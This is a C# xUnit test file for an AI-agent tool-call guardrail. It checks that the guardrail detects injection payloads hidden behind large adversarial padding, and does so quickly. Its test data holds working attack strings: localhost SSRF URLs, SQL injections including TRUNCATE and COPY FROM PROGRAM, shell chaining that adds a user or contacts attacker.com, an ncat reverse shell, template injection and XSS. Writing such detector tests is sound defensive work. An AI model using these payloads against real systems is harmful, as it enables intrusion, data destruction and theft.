using System.Diagnostics;
using AgentGuard.Core.Abstractions;
using AgentGuard.Core.Rules.ToolCall;
using FluentAssertions;
using Xunit;

namespace AgentGuard.Core.Tests.Rules;

// scans large, adversarially padded arguments on purpose, so it runs in the large-input collection
[Collection("Large inputs")]
public class ToolCallGuardrailRuleLargeInputTests
{
    private static string Repeat(string text, int count) => string.Concat(Enumerable.Repeat(text, count));

    // padding shaped to make each new pattern backtrack, then an injection only that pattern detects
    public static TheoryData<string, string, string> PaddedInjections => new()
    {
        { Repeat("http:", 40_000), " http://127.1/", "Localhost SSRF" },
        { Repeat("a.", 100_000), " localhost:8080", "Localhost SSRF" },
        { Repeat("//a", 60_000), " //0x7f000001/", "Localhost SSRF" },
        { Repeat("' OR ", 40_000), "x' OR 'a'='a", "SQL tautology injection" },
        { Repeat("1 OR ", 40_000), "1 OR 1=1", "SQL tautology injection" },
        { Repeat("'  ", 60_000), "admin'--", "SQL comment injection" },
        { Repeat("$(", 100_000), " $(id)", "Command substitution" },
        { Repeat(";\n", 100_000), "whoami", "Shell command chaining" },
        { Repeat("\n rm x", 50_000), "\nrm -rf /tmp/x", "Shell command chaining" },
        { Repeat("..;", 60_000), "/../../secret", "Directory traversal (../)" },
        { Repeat("%25", 60_000), "%2e%2e%2fsecret", "Encoded directory traversal" },
        { Repeat("{{self ", 30_000), "{{ config.items() }}", "Jinja2/Python template injection" },
        { Repeat("{{a ", 50_000), "{{ config.items() }}", "Jinja2/Python template injection" },
        { Repeat("{{", 100_000), " {{ self.__init__ }}", "Jinja2/Python template injection" },
        { Repeat("${a ", 50_000), "${T(java.lang.Runtime).getRuntime()}", "Server-side template injection" },
        { Repeat("#{", 100_000), " #{7*7}", "Expression language injection" },
        { Repeat("<script ", 30_000), "<script>alert(1)</script>", "Script tag XSS" },
        { Repeat("<svg ", 40_000), "<svg x onfocusin=alert(1)>", "SVG XSS" },
        { Repeat("ncat ", 40_000), "ncat 10.0.0.1 4444 -e /bin/sh", "Reverse shell patterns" },

        // the cases below pad to about 100 KB

        // authorities followed to their end however long, and hosts with no scheme
        { Repeat("http:a@", 15_000), " http://127.1/", "Localhost SSRF" },
        { Repeat("http:", 20_000) + "@", "127.0.0.1/", "Localhost SSRF" },
        { Repeat("http:", 10_000) + "@" + Repeat("a", 50_000), ".internal/", "DNS rebinding via special TLDs" },
        { Repeat("http:[", 20_000), " http://127.1/", "Localhost SSRF" },
        { Repeat(@"x://a.b\", 12_000), @" http://allowed.com\@127.0.0.1/", "Localhost SSRF" },
        { Repeat("a@", 50_000), " 127.0.0.1", "Localhost SSRF" },
        { Repeat("f:f:", 25_000), " ::1", "Localhost SSRF" },
        { Repeat("1.1.", 25_000), " 0177.0.0.1", "Localhost SSRF" },

        // SQL without white space, with line comments, with '+' for a space, and the newer shapes
        { Repeat("UNION(", 20_000), " 1 UNION(SELECT 1)", "SQL UNION injection" },
        { Repeat("-- \n", 25_000), "1 UNION -- x\nSELECT 1", "SQL UNION injection" },
        { Repeat("#\n", 50_000), "1 UNION#x\nSELECT 1", "SQL UNION injection" },
        { Repeat("#", 100_000), "\n1 UNION#x\nSELECT 1", "SQL UNION injection" },
        { Repeat("a+", 50_000), " 1+UNION+SELECT+1", "SQL UNION injection" },
        { Repeat("'||", 30_000), "x'||'1'='1", "SQL tautology injection" },
        { Repeat("' OR 1 ", 15_000), "' OR 2>1--", "SQL tautology injection" },
        { Repeat("' )", 30_000), " ' OR 1 LIKE 1--", "SQL tautology injection" },
        { Repeat("1 AND (", 15_000), " 1 AND (SELECT COUNT(*) FROM users) > 0", "SQL subquery injection" },
        { Repeat("SELECT (", 15_000), " 1 AND SLEEP(5)", "SQL time-based injection" },
        { Repeat("WHEN x ", 15_000), " 1 AND SLEEP(5)", "SQL time-based injection" },
        { Repeat("IF(a,", 20_000), " 1 AND SLEEP(5)", "SQL time-based injection" },
        { Repeat("COPY x FROM PROGRAM ", 5_000), "1; COPY x FROM PROGRAM 'id'", "SQL COPY PROGRAM injection" },
        { Repeat("UPDATE a SET ", 10_000), "UPDATE dbo.users SET admin=1", "SQL INSERT/UPDATE injection" },
        { Repeat("'; TRUNCATE ", 10_000), "x'; TRUNCATE users", "SQL batch terminator" },

        // commands with a file name for an argument, Windows commands, and shell quoting undone
        { Repeat("; cat a/", 12_500), "x; cat secrets.txt", "Shell command chaining" },
        { Repeat("; cat a.", 12_500), "x; cat secrets.txt", "Shell command chaining" },
        { Repeat("&& rm = ", 12_500), "x && rm backups", "Shell command chaining" },
        { Repeat("; ssh a@", 12_500), " x; ssh attacker.com", "Shell command chaining" },
        { Repeat("& type a.", 10_000), " x& type secret.txt", "Shell command chaining" },
        { Repeat("; net user a", 10_000), " x&& net user hacker P@ss /add", "Shell command chaining" },
        { Repeat("w'h'", 25_000), " x;w'h'oami", "Shell command chaining" },
        { Repeat("'", 100_000), " x;who$@ami", "Shell command chaining" },
        { Repeat("${IFS", 20_000), " x;cat${IFS}secret.txt", "Shell command chaining" },
        { Repeat("{a,", 30_000), " x;{cat,secret.txt}", "Shell command chaining" },

        // traversal nested or written with look-alikes
        { Repeat("..../", 20_000), "....//....//x", "Directory traversal (../)" },
        { Repeat("\uFF0E", 50_000), " \uFF0E\uFF0E\uFF0Fsecret", "Encoded directory traversal" },
    };

    [Theory]
    [MemberData(nameof(PaddedInjections))]
    public async Task ShouldDetectWithinBudget_WhenAnInjectionFollowsAdversarialPadding(string padding, string payload, string description)
    {
        var rule = new ToolCallGuardrailRule(new ToolCallGuardrailOptions { Categories = ToolCallInjectionCategory.All });
        var context = new GuardrailContext { Text = "", Phase = GuardrailPhase.Output };
        context.Properties[ToolCallGuardrailRule.ToolCallsKey] = new List<AgentToolCall>
        {
            new() { ToolName = "tool", Arguments = new Dictionary<string, string> { ["value"] = padding + payload } }
        };

        var stopwatch = Stopwatch.StartNew();
        var result = await rule.EvaluateAsync(context);
        stopwatch.Stop();

        result.IsBlocked.Should().BeTrue();
        ((List<ToolCallViolation>)context.Properties[ToolCallGuardrailRule.ViolationsKey]).Single()
            .Description.Should().Be(description);
        stopwatch.Elapsed.Should().BeLessThan(TimeSpan.FromSeconds(2));
    }
}
